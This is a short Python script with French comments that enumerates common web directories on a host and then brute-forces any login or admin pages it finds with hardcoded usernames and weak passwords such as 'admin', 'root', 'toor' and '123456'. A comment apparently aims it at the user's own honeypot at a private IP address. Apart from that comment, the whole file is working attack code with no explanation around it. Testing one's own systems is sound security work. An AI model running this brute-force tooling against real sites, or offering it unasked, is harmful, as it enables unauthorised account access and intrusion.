import requests

def directory_bruteforce(base_url, wordlist):
    print("\n[+] Démarrage de la recherche de répertoires...")
    found_dirs = []

    for word in wordlist:
        url = f"{base_url}/{word}"
        try:
            response = requests.get(url, timeout=2)
            if response.status_code in [200, 301, 302]:  # page trouvée ou redirection
                print(f"[!] Répertoire trouvé : {url} (code {response.status_code})")
                found_dirs.append(url)
        except requests.RequestException:
            continue

    return found_dirs

def login_bruteforce(login_url, usernames, passwords):
    print(f"\n[+] Démarrage brute-force sur : {login_url}")
    for username in usernames:
        for password in passwords:
            data = {"username": username.strip(), "password": password.strip()}
            try:
                response = requests.post(login_url, data=data, timeout=2)

                if "Welcome" in response.text or "Dashboard" in response.text or response.status_code == 302:
                    print(f"[!!] Connexion réussie avec : {username}/{password}")
                    return username, password
                else:
                    print(f"[-] Échec : {username}/{password}")
            except requests.RequestException:
                continue

    print("[-] Aucun identifiant correct trouvé.")
    return None, None

# ======== CONFIGURATION ========
base_url = "http://192.168.1.10"  # L’URL de ton honeypot
directory_wordlist = ["admin", "login", "config", "dashboard", "private"]
usernames = ["admin", "root", "user"]
passwords = ["admin", "123456", "password", "admin123", "toor"]
# Tu peux charger ces listes à partir de fichiers si tu veux
# ==============================

dirs = directory_bruteforce(base_url, directory_wordlist)

# Essaie brute-force sur les URLs trouvées contenant un formulaire
for url in dirs:
    if "login" in url or "admin" in url:
        login_bruteforce(url, usernames, passwords)
